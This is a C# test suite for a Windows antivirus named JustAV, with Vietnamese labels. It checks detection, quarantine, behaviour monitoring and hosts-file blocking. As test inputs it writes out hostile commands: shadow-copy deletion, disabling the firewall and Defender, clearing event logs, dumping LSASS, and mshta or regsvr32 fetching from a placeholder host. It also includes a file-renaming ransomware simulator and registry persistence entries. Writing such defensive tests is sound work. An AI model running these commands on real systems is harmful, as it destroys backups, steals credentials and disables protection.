using System;
using System.CodeDom.Compiler;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.IO;
using System.IO.Compression;
using System.Linq;
using System.Text;
using System.Threading;
using System.Windows.Forms;

namespace JustAV
{
    /// <summary>Chỉ dùng mẫu vô hại. Chuỗi thử AMSI của Microsoft chỉ nằm trong bộ nhớ, không ghi ra đĩa.</summary>
    static class Tests
    {
        static int failed;
        static void Check(string name, bool ok) { Console.WriteLine((ok ? "PASS  " : "FAIL  ") + name); if (!ok) failed++; }
        static byte[] A(string s) { return Encoding.ASCII.GetBytes(s); }
        static byte[] FakePe(params string[] strings)
        {
            var text = A(string.Join("\n", strings));
            var b = new byte[0x100 + text.Length];
            b[0] = (byte)'M'; b[1] = (byte)'Z';
            BitConverter.GetBytes(0x80).CopyTo(b, 0x3C);
            b[0x80] = (byte)'P'; b[0x81] = (byte)'E';
            Array.Copy(text, 0, b, 0x100, text.Length);
            return b;
        }
        static bool Wait(Func<bool> f, int ms) { for (int t = 0; t < ms; t += 50) { if (f()) return true; Thread.Sleep(50); } return f(); }
        static byte[] Zip(string name, byte[] data)
        {
            using (var ms = new MemoryStream())
            {
                using (var z = new ZipArchive(ms, ZipArchiveMode.Create, true)) using (var s = z.CreateEntry(name).Open()) s.Write(data, 0, data.Length);
                return ms.ToArray();
            }
        }
        static void Compile(string src, string exe)
        {
            var r = new Microsoft.CSharp.CSharpCodeProvider().CompileAssemblyFromSource(new CompilerParameters { GenerateExecutable = true, OutputAssembly = exe }, src);
            if (r.Errors.HasErrors) throw new Exception(r.Errors[0].ToString());
        }

        [STAThread]
        static int Main()
        {
            Console.OutputEncoding = Encoding.UTF8;
            string root = Path.Combine(Path.GetTempPath(), "JustAVTest-" + Guid.NewGuid().ToString("N").Substring(0, 8));
            string data = Path.Combine(root, "data"), box = Path.Combine(root, "box");
            Directory.CreateDirectory(box);
            try
            {
                using (var e = new Engine(data))
                {
                    Detection(e, box);
                    var q = new Quarantine(data);
                    QuarantineTests(e, q, box);
                    MonitorTests(e, q, box);
                }
                DbTests(root);
                UpdateTests(root);
                CloudTests(root);
                using (var e = new Engine(Path.Combine(root, "behdata")))
                { var q = new Quarantine(Path.Combine(root, "behdata")); BehaviorTests(e, q, root); }
                using (var e = new Engine(Path.Combine(root, "newdata")))
                {
                    ArchiveMacroTests(e, box);
                    WebGuardTests();
                    SystemScanTests(e);
                    MemoryScanTests(e, Path.Combine(root, "mem"));
                    AmsiProviderTests();
                    RuleFileTests(root);
                }
                Screens(root, Path.Combine(root, "ui"));
            }
            finally { Directory.Delete(Lp.X(root).StartsWith(@"\\?\") ? root : @"\\?\" + root, true); }
            Console.WriteLine(failed == 0 ? "TAT CA DAT" : failed + " LOI");
            return failed;
        }

        static void Detection(Engine e, string box)
        {
            Check("tệp sạch", e.ScanBytes("a.txt", A("xin chao")).Level == Level.Clean);
            Check("chuỗi thử nghiệm", e.ScanBytes("a.txt", A("x" + Engine.TestMarker)).Level == Level.Malicious);
            Check("chuỗi thử trong zip lồng zip", e.ScanBytes("a.zip", Zip("b.zip", Zip("c.txt", A(Engine.TestMarker)))).Level == Level.Malicious);
            Check("zip sạch", e.ScanBytes("a.zip", Zip("c.txt", A("ok"))).Level == Level.Clean);
            Check("zip hỏng không gây lỗi", e.ScanBytes("a.zip", A("PK\x03\x04garbage")).Partial);
            var amsi = e.ScanBytes("amsi.txt", A("AMSI Test Sample: " + string.Join("-", new[] { "7e72c3ce", "861b", "4339", "8740", "0ac1484c1386" })));
            Check("AMSI/Defender nhận mẫu thử của Microsoft [" + amsi.Threat + "]", amsi.Threat == "Defender.PhatHien");
            byte[] self = File.ReadAllBytes(Path.Combine(Environment.SystemDirectory, "where.exe"));
            Check("exe đội lốt pdf", e.ScanBytes("hoadon.pdf", self).Level == Level.Suspicious);
            Check("đuôi kép", e.ScanBytes("hoadon.pdf.exe", self).Level == Level.Suspicious);
            Check("script tắt sao lưu chỉ là nghi ngờ", e.ScanBytes("a.bat", A("vssadmin.exe delete shadows /all")).Level == Level.Suspicious);
            Check("bat thường là sạch", e.ScanBytes("a.bat", A("@echo off\r\ncopy a b")).Level == Level.Clean);
            Check("script tắt tường lửa", e.ScanBytes("a.bat", A("netsh advfirewall set allprofiles state off")).Level == Level.Suspicious);
            Check("script xóa nhật ký", e.ScanBytes("a.bat", A("wevtutil cl System")).Level == Level.Suspicious);
            Check("script đánh cắp mật khẩu", e.ScanBytes("a.ps1", A("procdump.exe -ma lsass.exe lsass.dmp")).Level == Level.Suspicious);
            Check("script tải và chạy mshta", e.ScanBytes("a.bat", A("mshta http://example.invalid/x.hta")).Level == Level.Suspicious);
            Check("lối tắt chạy PowerShell ẩn/mã hóa", e.ScanBytes("shortcut.lnk", Encoding.Unicode.GetBytes("powershell -w hidden -enc AAAA")).Level == Level.Suspicious);
            Check("lối tắt ngụy trang đuôi kép", e.ScanBytes("hoadon.pdf.lnk", A("x")).Level == Level.Suspicious);
            Check("PE ghi chú tống tiền", e.ScanBytes("ransom.exe", FakePe("your files are encrypted", "send bitcoin", ".onion")).Level == Level.Suspicious);
            Check("PE tiêm tiến trình APC", e.ScanBytes("inject.exe", FakePe("VirtualAllocEx", "WriteProcessMemory", "QueueUserAPC")).Level == Level.Suspicious);
            Check("PE sạch không bị báo nhầm", e.ScanBytes("clean.exe", FakePe("hello world")).Level == Level.Clean);
            Check("file hệ thống sạch", e.ScanFile(Path.Combine(Environment.SystemDirectory, "notepad.exe")).Level == Level.Clean);
            string f = Path.Combine(box, "h.bin"), list = Path.Combine(box, "list.csv");
            File.WriteAllText(f, "noi dung bat ky");
            File.WriteAllText(list, "\"" + Engine.HashFile(f).ToUpperInvariant() + "\",ten\r\nrac");
            Check("nhập hash", e.Db.Import(list) == 1 && e.Db.Import(list) == 0);
            Check("khớp hash", e.ScanFile(f).Threat == "Hash.MaDocDaBiet");
            string eicHash = Path.Combine(box, "eic-hash.txt");
            File.WriteAllText(eicHash, "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f");
            e.Db.Import(eicHash);
            byte[] eicar = Convert.FromBase64String("WDVPIVAlQEFQWzRcUFpYNTQoUF4pN0NDKTd9JEVJQ0FSLVNUQU5EQVJELUFOVElWSVJVUy1URVNULUZJTEUhJEgrSCo=");
            Check("EICAR khớp hash (quét trong bộ nhớ, không ghi đĩa)", e.ScanBytes("eicar.com", eicar).Level == Level.Malicious);
            Check("tệp không tồn tại là lỗi, không phải sạch", e.ScanFile(Path.Combine(box, "none")).Level == Level.Error);
            string locked = Path.Combine(box, "locked");
            using (new FileStream(locked, FileMode.Create, FileAccess.Write, FileShare.None)) Check("tệp bị khóa báo lỗi", e.ScanFile(locked).Level == Level.Error);

            string deep = box; while (deep.Length < 330) deep = Path.Combine(deep, "thu-muc-rat-dai-0123456789");
            Directory.CreateDirectory(Lp.X(deep)); string df = Path.Combine(deep, "sau.txt");
            File.WriteAllText(Lp.X(df), "deep " + Engine.TestMarker);
            var dj = new ScanJob(e); dj.Run(Targets.Walk(box)); ScanResult dr = dj.Found.FirstOrDefault(x => x.Path == df);
            Check("quét được đường dẫn " + df.Length + " ký tự", dr != null);
            var dq = new Quarantine(Path.Combine(box, "dq")); dq.Add(dr); bool gone = !File.Exists(Lp.X(df)); dq.Restore(dq.List()[0]);
            Check("cách ly/khôi phục đường dẫn dài", gone && File.Exists(Lp.X(df)));

            string[] sys = Directory.GetFiles(Environment.SystemDirectory, "*.exe").Take(150).ToArray();
            var j = new ScanJob(e); var sw = Stopwatch.StartNew(); j.Run(sys);
            Check("không báo nhầm trên " + j.Scanned + " tệp hệ thống (" + sw.ElapsedMilliseconds + " ms)", j.Scanned > 50 && j.Found.IsEmpty);
        }

        static void QuarantineTests(Engine e, Quarantine q, string box)
        {
            string f = Path.Combine(box, "Tệp có dấu.txt"), body = "abc " + Engine.TestMarker;
            File.WriteAllText(f, body); File.SetAttributes(f, FileAttributes.ReadOnly);
            var item = q.Add(e.ScanFile(f));
            Check("cách ly xóa tệp gốc (kể cả chỉ đọc)", !File.Exists(f) && q.List().Count == 1);
            File.WriteAllText(f, "khac");
            bool refused = false; try { q.Restore(item); } catch (IOException) { refused = true; }
            Check("khôi phục không ghi đè", refused && File.ReadAllText(f) == "khac" && q.List().Count == 1);
            File.Delete(f); e.Allow(item.Sha256); q.Restore(q.List()[0]);
            Check("khôi phục nguyên vẹn", File.ReadAllText(f) == body && q.List().Count == 0);
            Check("tệp tin cậy không bị báo lại", e.ScanFile(f).Level == Level.Clean);
            File.WriteAllText(f, "v2 " + Engine.TestMarker); var old = e.ScanFile(f); File.WriteAllText(f, "da doi");
            refused = false; try { q.Add(old); } catch (IOException) { refused = true; }
            Check("tệp đổi sau khi quét không bị xóa", refused && File.Exists(f) && q.List().Count == 0);
            refused = false; try { q.Add(new ScanResult { Path = Path.Combine(Environment.SystemDirectory, "notepad.exe") }); } catch (IOException) { refused = true; }
            Check("không đụng tới thư mục Windows", refused);
        }

        static void MonitorTests(Engine e, Quarantine q, string box)
        {
            string watch = Path.Combine(box, "watch"), outside = Path.Combine(box, "outside");
            Directory.CreateDirectory(watch); Directory.CreateDirectory(outside);
            var hits = new List<string>();
            using (var m = new Monitor(e, q, new List<string> { watch }, false))
            {
                m.Detected += x => { lock (hits) hits.Add(Path.GetFileName(x.Result.Path) + ":" + (x.Item != null)); };
                m.Info += s => Console.WriteLine("      info: " + s);
                m.Start();
                string f = Path.Combine(watch, "moi.cmd"), ok = Path.Combine(watch, "sach.cmd"), sus = Path.Combine(watch, "a.bat");
                File.WriteAllText(f, "rt " + Engine.TestMarker); File.WriteAllText(ok, "sach"); File.WriteAllText(sus, "vssadmin delete shadows");
                var sw = Stopwatch.StartNew();
                Check("thời gian thực cách ly tệp mới", Wait(() => !File.Exists(f), 8000)); Console.WriteLine("      " + sw.ElapsedMilliseconds + " ms");
                Check("nghi ngờ: cách ly trước rồi hỏi", Wait(() => { lock (hits) return hits.Contains("a.bat:True"); }, 5000) && !File.Exists(sus));
                m.QuarantineSuspicious = false; File.WriteAllText(sus, "vssadmin delete shadows /q");
                Check("nghi ngờ, tắt tùy chọn: chỉ hỏi", Wait(() => { lock (hits) return hits.Contains("a.bat:False"); }, 5000) && File.Exists(sus));
                m.QuarantineSuspicious = true;
                Check("tệp sạch còn nguyên", File.Exists(ok));
                string d = Path.Combine(outside, "dir"); Directory.CreateDirectory(d);
                File.WriteAllText(Path.Combine(d, "in.cmd"), "dir " + Engine.TestMarker); Directory.Move(d, Path.Combine(watch, "dir"));
                Check("thư mục được chuyển vào", Wait(() => !File.Exists(Path.Combine(watch, "dir", "in.cmd")), 8000));

                string exe = Path.Combine(outside, "mau.exe");
                Compile("class P{static void Main(){System.Console.Title=\"" + Engine.TestMarker + "\";System.Threading.Thread.Sleep(60000);}}", exe);
                using (var p = Process.Start(new ProcessStartInfo(exe) { UseShellExecute = false, CreateNoWindow = true }))
                {
                    sw.Restart();
                    bool killed = p.WaitForExit(10000);
                    Check("dừng và cách ly chương trình đang chạy", killed && Wait(() => !File.Exists(exe), 5000)); Console.WriteLine("      " + sw.ElapsedMilliseconds + " ms");
                    if (!killed) p.Kill();
                }
            }
        }

        static void DbTests(string root)
        {
            string file = Path.Combine(root, "t.db"), txt = Path.Combine(root, "t.txt");
            var rnd = new Random(1); var known = new List<byte[]>();
            using (var w = new StreamWriter(txt))
                for (int i = 0; i < 300000; i++)
                {
                    var b = new byte[i % 2 == 0 ? 32 : 16]; rnd.NextBytes(b);
                    if (i % 3000 < 2) known.Add(b);
                    w.WriteLine(BitConverter.ToString(b).Replace("-", "").ToLowerInvariant());
                }
            using (var db = new HashDb(file))
            {
                Check("kho: nhập 300.000 mẫu", db.Import(txt) == 300000 && db.Count == 300000);
                Check("kho: nhập lại không trùng", db.Import(txt) == 0 && db.Count == 300000);
                var sw = Stopwatch.StartNew();
                Check("kho: tìm thấy mọi mẫu đã nhập", known.All(db.Contains));
                var x = new byte[32]; int wrong = 0; for (int i = 0; i < 2000; i++) { rnd.NextBytes(x); if (db.Contains(x)) wrong++; }
                Check("kho: không khớp nhầm 2.000 hash lạ", wrong == 0);
                Console.WriteLine("      " + (sw.Elapsed.TotalMilliseconds * 1000 / 2200).ToString("0") + " µs mỗi lần tra");
                string csv = Path.Combine(root, "c.csv"), sha = new string('a', 64), imp = new string('b', 32);
                File.WriteAllText(csv, "# \"first_seen\",\"sha256\"\n\"2026-12-17\", \"" + sha + "\", \"" + imp + "\", \"x.exe\"\n");
                File.WriteAllBytes(Path.Combine(root, "c.zip"), Zip("full.csv", File.ReadAllBytes(csv)));
                Check("kho: CSV nén chỉ lấy SHA-256", db.Import(Path.Combine(root, "c.zip")) == 1
                    && db.Contains(Enumerable.Repeat((byte)0xAA, 32).ToArray()) && !db.Contains(Enumerable.Repeat((byte)0xBB, 16).ToArray()));
            }
            using (var db = new HashDb(file)) Check("kho: còn nguyên sau khi mở lại", db.Count == 300001 && db.Contains(known[0]));
        }

        static void UpdateTests(string root)
        {
            string data = Path.Combine(root, "upd"), sample = Path.Combine(root, "mau.bin");
            File.WriteAllText(sample, "mau gia lap"); string sha = Engine.HashFile(sample);
            var logs = new List<string>(); var urls = new List<string>();
            using (var c = new Core(data))
            {
                c.Logged += logs.Add;
                c.Updater.Fetch = (u, to) => { urls.Add(u); File.WriteAllText(to, sha); };
                c.Updater.RunOnce(false);
                Check("cập nhật: không có khóa thì chỉ dùng nguồn công khai", urls.Count == 1 && urls[0].StartsWith("https://malshare.com/"));
                Check("cập nhật: mẫu mới nhận diện được ngay", c.Engine.ScanFile(sample).Level == Level.Malicious);
                c.Key = "bi-mat-123"; urls.Clear(); c.Updater.RunOnce(false);
                Check("cập nhật: có khóa thì tải MalwareBazaar, chưa đến hạn thì không tải lại", urls.Count == 1 && urls[0].Contains("/bi-mat-123/recent.csv"));
                Check("khóa không lộ trong cài đặt và nhật ký", !File.ReadAllText(Path.Combine(data, "settings.txt")).Contains("bi-mat-123") && !logs.Any(l => l.Contains("bi-mat-123")) && c.Key == "bi-mat-123");
                c.Updater.Fetch = (u, to) => { throw new System.Net.WebException("mat mang"); };
                c.Updater.RunOnce(true);
                Check("cập nhật: mất mạng không làm hỏng kho", c.Engine.HashCount == 1 && c.Updater.Status.Contains("mat mang"));
            }
            data = Path.Combine(root, "real");
            using (var c = new Core(data))
            {
                c.Updater.RunOnce(false);
                Check("cập nhật thật qua mạng [" + c.Updater.Status + ", " + c.Engine.HashCount + " mẫu]", c.Engine.HashCount > 0);
                c.Key = "SAI-KHOA"; c.Updater.RunOnce(false);
                Check("khóa sai được báo rõ", c.Updater.Status.Contains("khóa cập nhật không hợp lệ"));
            }
        }

        static void CloudTests(string root)
        {
            // Phân tích phản hồi VirusTotal v3 (không gọi mạng).
            string js = "{\"data\":{\"attributes\":{\"last_analysis_stats\":{\"harmless\":60,\"malicious\":57,\"suspicious\":1,\"undetected\":4}}}}";
            Check("đám mây: đọc đúng số máy quét báo độc", Cloud.ParseMalicious(js) == 57);
            Check("đám mây: không có số liệu thì coi là 0", Cloud.ParseMalicious("{}") == 0 && Cloud.ParseMalicious(null) == 0);

            string data = Path.Combine(root, "cloud"), box = Path.Combine(root, "cloudbox");
            Directory.CreateDirectory(box);
            using (var c = new Core(data))
            {
                var hits = new List<string>();
                c.Detected += f => { lock (hits) hits.Add(f.Result.Threat + ":" + (f.Item != null)); };
                c.VtKey = "khoa-bi-mat-vt";
                var seen = new List<string>();
                c.Cloud.Fetch = (sha, key) => { lock (seen) seen.Add(sha); return new CloudResp { Status = 200, Body = js }; };

                string bad = Path.Combine(box, "crack.bat");
                File.WriteAllText(bad, "@echo off\r\necho vo hai");   // nội dung vô hại: engine nội bộ coi là sạch
                Check("đám mây: engine nội bộ coi tệp này là sạch", c.Engine.ScanFile(bad).Level == Level.Clean);
                Check("đám mây: VirusTotal báo độc thì cách ly tệp lạ",
                    Wait(() => !File.Exists(bad), 8000) && c.Quarantine.List().Any(q => q.Threat.StartsWith("VirusTotal.")));
                Check("đám mây: chỉ gửi mã hash, không gửi đường dẫn/nội dung",
                    seen.Count >= 1 && seen[0].Length == 64 && !seen[0].Contains("crack"));
                Check("đám mây: khóa VirusTotal không lộ trong cài đặt",
                    !File.ReadAllText(Path.Combine(data, "settings.txt")).Contains("khoa-bi-mat-vt") && c.VtKey == "khoa-bi-mat-vt");

                // Tệp trong thư mục Windows không bao giờ bị gửi đi tra cứu.
                seen.Clear();
                c.Engine.ScanFile(Path.Combine(Environment.SystemDirectory, "notepad.exe"));
                Thread.Sleep(300);
                Check("đám mây: tệp hệ thống không bị tra cứu", seen.Count == 0);

                // VirusTotal chưa từng thấy (404): không kết luận là độc.
                string unk = Path.Combine(box, "unknown.bat");
                File.WriteAllText(unk, "@echo off\r\necho khac");
                c.Cloud.Fetch = (sha, key) => new CloudResp { Status = 404, Body = "{}" };
                c.Engine.ScanFile(unk);
                Thread.Sleep(600);
                Check("đám mây: VirusTotal chưa biết thì để nguyên tệp", File.Exists(unk));

                // Không có khóa thì không tra cứu gì cả.
                seen.Clear();
                c.VtKey = "";
                c.Cloud.Fetch = (sha, key) => { lock (seen) seen.Add(sha); return new CloudResp { Status = 200, Body = js }; };
                string noKey = Path.Combine(box, "nokey.bat");
                File.WriteAllText(noKey, "@echo off\r\necho n");
                c.Engine.ScanFile(noKey);
                Thread.Sleep(300);
                Check("đám mây: không có khóa thì không gửi gì", seen.Count == 0 && File.Exists(noKey));
            }
        }

        static void BehaviorTests(Engine e, Quarantine q, string root)
        {
            string box = Path.Combine(root, "behbox"); Directory.CreateDirectory(box);

            // --- 3. So khớp lệnh phá hoại (thuần chuỗi, không chạy gì) ---
            Check("lệnh: bắt vssadmin delete shadows", Behavior.MatchDestructive("C:\\Windows\\System32\\vssadmin.exe delete shadows /all /quiet") != null);
            Check("lệnh: bắt wmic shadowcopy delete", Behavior.MatchDestructive("wmic shadowcopy delete") != null);
            Check("lệnh: bắt lệnh tắt Defender", Behavior.MatchDestructive("powershell -c Set-MpPreference -DisableRealtimeMonitoring $true") != null);
            Check("lệnh: phân biệt mức cao/thấp", Behavior.MatchDestructive("vssadmin delete shadows")[2] == "1" && Behavior.MatchDestructive("cipher /w:C")[2] == "0");
            Check("lệnh: bắt tắt tường lửa", Behavior.MatchDestructive("netsh advfirewall set allprofiles state off") != null);
            Check("lệnh: bắt xóa nhật ký", Behavior.MatchDestructive("wevtutil.exe cl System") != null);
            Check("lệnh: bắt thêm loại trừ Defender", Behavior.MatchDestructive("powershell Add-MpPreference -ExclusionPath C:\\") != null);
            Check("lệnh: bắt dừng dịch vụ bảo mật", Behavior.MatchDestructive("sc stop WinDefend") != null);
            Check("lệnh: bắt mshta tải từ mạng", Behavior.MatchDestructive("mshta https://example.invalid/a.hta") != null);
            Check("lệnh: bắt regsvr32 scrobj", Behavior.MatchDestructive("regsvr32 /s /n /u /i:http://example.invalid/a.sct scrobj.dll") != null);
            Check("lệnh: bắt đánh cắp LSASS", Behavior.MatchDestructive("procdump.exe -ma lsass.exe C:\\temp\\a.dmp") != null);
            Check("lệnh: bắt tạo tác vụ đáng ngờ", Behavior.MatchDestructive("schtasks /create /tn x /tr powershell -enc AAA") != null);
            Check("lệnh: không báo nhầm lệnh thường", Behavior.MatchDestructive("dir c:\\ /s") == null && Behavior.MatchDestructive("") == null && Behavior.MatchDestructive(null) == null);

            // --- 1a. Không còn tạo tệp mồi ẩn; tự dọn tệp mồi của bản cũ ---
            string legacy = Path.Combine(box, "legacy");
            Directory.CreateDirectory(legacy);
            string oldCanary = Path.Combine(legacy, "zzz_justAV_vault.pdf");
            File.WriteAllText(oldCanary, "justAV ransomware canary. Do not edit or delete.");
            File.SetAttributes(oldCanary, FileAttributes.Hidden);
            string keep = Path.Combine(legacy, "~$0_justAV_backup.docx");
            File.WriteAllText(keep, "du lieu nguoi dung");
            using (var b = new Behavior(e, q, new List<string> { legacy }, false))
            {
                b.Start();
                Thread.Sleep(300);
                Check("không tạo tệp mồi mới và dọn tệp mồi cũ", !File.Exists(oldCanary) && Directory.GetFiles(legacy).Length == 1 && File.Exists(keep));
            }

            // --- 1b. Phát hiện mã hóa tống tiền không cần tệp mồi: đổi hàng loạt tệp sang đuôi .locked ---
            string cf = Path.Combine(box, "burst"); Directory.CreateDirectory(cf);
            for (int i = 0; i < 3; i++) File.WriteAllText(Path.Combine(cf, "tai-lieu-" + i + ".txt"), "noi dung " + i);
            using (var b = new Behavior(e, q, new List<string> { cf }, false))
            {
                var hits = new List<string>();
                b.Detected += x => { lock (hits) hits.Add(x.Result.Threat + ":" + (x.Item != null)); };
                b.Info += s => Console.WriteLine("      info: " + s);
                b.Start();
                Thread.Sleep(300);
                string helper = Path.Combine(box, "ransim.exe");
                Compile("class P{static void Main(string[] a){var hs=new System.Collections.Generic.List<System.IO.FileStream>();foreach(var f in System.IO.Directory.GetFiles(a[0],\"*.txt\")){var h=new System.IO.FileStream(f,System.IO.FileMode.Open,System.IO.FileAccess.ReadWrite,System.IO.FileShare.ReadWrite|System.IO.FileShare.Delete);hs.Add(h);h.Seek(0,System.IO.SeekOrigin.End);h.WriteByte(7);h.Flush(true);System.IO.File.Move(f,f+\".locked\");System.Threading.Thread.Sleep(150);}System.Threading.Thread.Sleep(60000);}}", helper);
                var sw = Stopwatch.StartNew();
                using (var p = Process.Start(new ProcessStartInfo(helper, "\"" + cf + "\"") { UseShellExecute = false, CreateNoWindow = true }))
                {
                    bool killed = p.WaitForExit(12000);
                    Check("tống tiền: dừng và cách ly tiến trình đổi đuôi hàng loạt", killed && Wait(() => !File.Exists(Lp.X(helper)), 5000));
                    Console.WriteLine("      " + sw.ElapsedMilliseconds + " ms");
                    Check("tống tiền: báo đúng loại mã hóa tống tiền", Wait(() => { lock (hits) return hits.Contains("Behavior.MaHoaTongTien:True"); }, 2000));
                    if (!p.HasExited) p.Kill();
                }
            }

            // --- 2. Canh mục tự khởi động: chương trình vừa thêm vào Run bị phát hiện ---
            string mal = Path.Combine(box, "autostart-mau.exe");
            File.WriteAllText(mal, "autostart " + Engine.TestMarker); // nội dung = mẫu thử vô hại -> engine coi là mã độc
            using (var b = new Behavior(e, q, new List<string>(), false))
            {
                var hits = new List<string>();
                b.Detected += x => { lock (hits) hits.Add(x.Result.Path); };
                b.Start();
                const string runKey = @"Software\Microsoft\Windows\CurrentVersion\Run";
                const string valName = "justAVBehaviorTest";
                try
                {
                    using (var k = Microsoft.Win32.Registry.CurrentUser.OpenSubKey(runKey, true)) k.SetValue(valName, "\"" + mal + "\"");
                    Check("tự khởi động: phát hiện chương trình vừa thêm vào Run", Wait(() => { lock (hits) return hits.Contains(mal); }, 9000));
                    Check("tự khởi động: đã cách ly mẫu thử", !File.Exists(Lp.X(mal)));

                    // Bổ sung: IFEO Debugger (hijack tiến trình hệ thống như sethc.exe) cũng bị bắt.
                    string mal2 = Path.Combine(box, "ifeo-mau.exe");
                    File.WriteAllText(mal2, "ifeo " + Engine.TestMarker);
                    const string ifeoKey = @"Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\justAVBehaviorTest.exe";
                    try
                    {
                        using (var k = Microsoft.Win32.Registry.CurrentUser.CreateSubKey(ifeoKey)) k.SetValue("Debugger", "\"" + mal2 + "\"");
                        Check("tự khởi động: phát hiện IFEO Debugger mới", Wait(() => { lock (hits) return hits.Contains(mal2); }, 12000));
                        Check("tự khởi động: đã cách ly mẫu IFEO", !File.Exists(Lp.X(mal2)));
                    }
                    finally { Microsoft.Win32.Registry.CurrentUser.DeleteSubKeyTree(ifeoKey, false); }
                }
                finally { using (var k = Microsoft.Win32.Registry.CurrentUser.OpenSubKey(runKey, true)) if (k != null) k.DeleteValue(valName, false); }
            }

            // --- 3b. Canh lệnh (qua WMI): tiến trình chạy lệnh xóa sao lưu bị cảnh báo ---
            using (var b = new Behavior(e, q, new List<string>(), true) { QuarantineSuspicious = false }) // không dừng để test an toàn
            {
                var al = new List<string>();
                b.Alarm += (t, d) => { lock (al) al.Add(t); };
                b.Info += s => Console.WriteLine("      info: " + s);
                b.Start();
                Thread.Sleep(300);
                // Chuỗi "vssadmin delete shadows" chỉ là VĂN BẢN in ra; Start-Sleep giữ tiến trình sống đủ để vòng dò bắt. Không thực thi gì phá hoại.
                Process.Start(new ProcessStartInfo("powershell.exe", "-NoProfile -Command \"Start-Sleep -Seconds 6; Write-Output 'vssadmin delete shadows'\"") { UseShellExecute = false, CreateNoWindow = true });
                Check("lệnh: cảnh báo tiến trình mang lệnh xóa sao lưu trên dòng lệnh", Wait(() => { lock (al) return al.Count > 0; }, 12000));
            }
        }

        static void Shot(Form f, string name)
        {
            Application.DoEvents();
            using (var b = new Bitmap(f.Width, f.Height)) { f.DrawToBitmap(b, new Rectangle(Point.Empty, b.Size)); b.Save(Path.Combine(AppDomain.CurrentDomain.BaseDirectory, name + ".png")); }
        }

        static void ArchiveMacroTests(Engine e, string box)
        {
            Check("macro: AutoOpen + CreateObject là nghi ngờ", e.ScanBytes("Module1.bas", A("Sub AutoOpen()\r\nCreateObject(\"WScript.Shell\").Run \"powershell -w hidden\"\r\nEnd Sub")).Level == Level.Suspicious);
            Check("macro: lành tính không báo", e.ScanBytes("Module1.bas", A("Sub Hello()\r\nMsgBox \"hi\"\r\nEnd Sub")).Level == Level.Clean);
            byte[] docm = Zip("word/vbaProject.bin", A("Sub Document_Open()\nCreateObject(\"MSXML2.ServerXMLHTTP\").Open \"GET\", \"http://example.invalid/a\"\nShell \"powershell -w hidden\"\nEnd Sub"));
            Check("docm: macro độc hại trong vbaProject.bin bị bắt", e.ScanBytes("hoadon.docm", docm).Level == Level.Suspicious);
            byte[] xlsm = Zip("xl/vbaProject.bin", A("Sub Workbook_Open()\nShell \"calc.exe\"\nEnd Sub"));
            Check("xlsm: macro lành/simple không báo mã độc", e.ScanBytes("bang.xlsm", xlsm).Level != Level.Malicious);
            Check("docx: không có macro thì sạch", e.ScanBytes("hoadon.docx", Zip("word/document.xml", A("<w:document>xin chao</w:document>"))).Level == Level.Clean);

            // TAR được giải nén bằng tar.exe có sẵn của Windows.
            string src = Path.Combine(box, "tarsrc"), tar = Path.Combine(box, "goi-kiem-thu.tar");
            Directory.CreateDirectory(src);
            File.WriteAllText(Path.Combine(src, "xoa.bat"), "@echo off\r\nvssadmin.exe delete shadows /all\r\n");
            var p = Process.Start(new ProcessStartInfo("tar.exe", "-cf \"" + tar + "\" -C \"" + src + "\" xoa.bat") { UseShellExecute = false, CreateNoWindow = true, RedirectStandardError = true, RedirectStandardOutput = true });
            if (p != null) { p.StandardError.ReadToEnd(); p.WaitForExit(15000); p.Dispose(); }
            Check("tar: tạo được tệp kiểm thử", File.Exists(tar));
            var tr = e.ScanFile(tar);
            Check("tar: giải nén và phát hiện script xóa sao lưu bên trong [" + tr.Threat + "]", tr.Level == Level.Suspicious);

            // 7z được bsdtar tạo và giải nén trên Windows 10/11 (nếu bản tar.exe hỗ trợ ghi 7z).
            string seven = Path.Combine(box, "goi-kiem-thu.7z");
            var p7 = Process.Start(new ProcessStartInfo("tar.exe", "-a -cf \"" + seven + "\" -C \"" + src + "\" xoa.bat") { UseShellExecute = false, CreateNoWindow = true, RedirectStandardError = true, RedirectStandardOutput = true });
            if (p7 != null) { p7.StandardError.ReadToEnd(); p7.WaitForExit(15000); p7.Dispose(); }
            if (File.Exists(seven))
            {
                var r7 = e.ScanFile(seven);
                Check("7z: giải nén và phát hiện script bên trong [" + r7.Threat + "]", r7.Level == Level.Suspicious);
            }
        }

        static void WebGuardTests()
        {
            var list = WebGuard.ParseHosts("# comment\n0.0.0.0 bad.example.com\n127.0.0.1 good.example.org # x\n0.0.0.0 bad.example.com\nnot a host\n0.0.0.0 localhost\n0.0.0.0 evil.example.net\r\n");
            Check("chặn web: chỉ giữ tên miền hợp lệ, bỏ trùng", list.Count == 3 && list.Contains("bad.example.com") && list.Contains("good.example.org") && list.Contains("evil.example.net"));
            string built = WebGuard.BuildHosts("127.0.0.1 localhost\n", new[] { "a.example.com", "b.example.com" });
            Check("chặn web: chèn đoạn vào hosts", built.Contains("127.0.0.1 localhost") && built.Contains("0.0.0.0 a.example.com") && built.Contains(WebGuard.StartMarker) && built.Contains(WebGuard.EndMarker));
            string rebuilt = WebGuard.BuildHosts(built, new[] { "c.example.com" });
            Check("chặn web: cập nhật lại không nhân bản đoạn cũ", rebuilt.IndexOf(WebGuard.StartMarker) == rebuilt.LastIndexOf(WebGuard.StartMarker) && rebuilt.Contains("0.0.0.0 c.example.com") && !rebuilt.Contains("a.example.com") && rebuilt.Contains("127.0.0.1 localhost"));
            Check("chặn web: gỡ sạch đoạn của justAV", WebGuard.StripHosts(built).Trim() == "127.0.0.1 localhost");
            var applied = WebGuard.AppliedDomains("127.0.0.1 localhost\n0.0.0.0 rieng.example.com\n" + built);
            Check("chặn web: chỉ đọc tên miền trong đoạn của justAV", applied.Count == 2 && applied[0] == "a.example.com" && applied[1] == "b.example.com");
            Check("chặn web: hosts không có đoạn justAV thì chưa chặn gì", WebGuard.AppliedDomains("0.0.0.0 rieng.example.com\n").Count == 0 && WebGuard.AppliedDomains(null).Count == 0);
            var merged = WebGuard.Merge(new[] { "c.example.com", "a.example.com" }, new[] { "b.example.com", "A.example.com" });
            Check("chặn web: gộp danh sách, xếp theo tên, phân biệt đang chặn / chưa áp dụng",
                string.Join(",", merged.Select(d => d.Name + ":" + d.Blocking)) == "a.example.com:True,b.example.com:True,c.example.com:False");
            var noKey = WebGuard.UrlCandidates("", "");
            Check("chặn web: chưa có khóa thì dùng nguồn công khai", noKey.Count == 1 && noKey[0] == WebGuard.KeylessUrl);
            var withKey = WebGuard.UrlCandidates("", "K+1");
